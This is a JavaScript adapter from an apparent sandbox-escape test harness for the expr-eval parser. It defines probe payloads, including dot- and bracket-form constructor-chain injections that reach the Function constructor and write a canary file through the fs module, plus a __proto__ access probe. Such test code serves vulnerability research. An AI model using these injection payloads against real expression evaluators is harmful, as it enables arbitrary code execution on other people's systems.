// Adapter: expr-eval (second, non-article target used to validate that the
// probe corpus produces sensible BLOCKED/NO-ESCAPE verdicts off-CVE).
const path = require('path');

function load(modulePath) {
    const pkgRoot = path.resolve(modulePath);
    const { Parser } = require(pkgRoot);
    const pkg = require(path.join(pkgRoot, 'package.json'));
    return { Parser, version: pkg.version };
}

function body(ctx) {
    const write = `process.getBuiltinModule('fs').writeFileSync(${JSON.stringify(ctx.canary)},${JSON.stringify(ctx.marker)})`;
    return `return ${write},1`;
}

module.exports = {
    name: 'expr-eval',
    load,
    payloads: [
        {
            id: 'baseline',
            baseline: true,
            run: (loaded) => new loaded.Parser().parse('x.y').evaluate({ x: { y: 7 } }),
        },
        {
            id: 'dot-constructor-chain',
            run: (loaded, ctx) => new loaded.Parser()
                .parse(`x.constructor.constructor(${JSON.stringify(body(ctx))})()`)
                .evaluate({ x: {} }),
        },
        {
            id: 'bracket-constructor-chain',
            run: (loaded, ctx) => new loaded.Parser()
                .parse(`x["constructor"]["constructor"](${JSON.stringify(body(ctx))})()`)
                .evaluate({ x: {} }),
        },
        {
            id: 'proto-member',
            run: (loaded) => new loaded.Parser().parse('x.__proto__').evaluate({ x: {} }),
        },
    ],
};
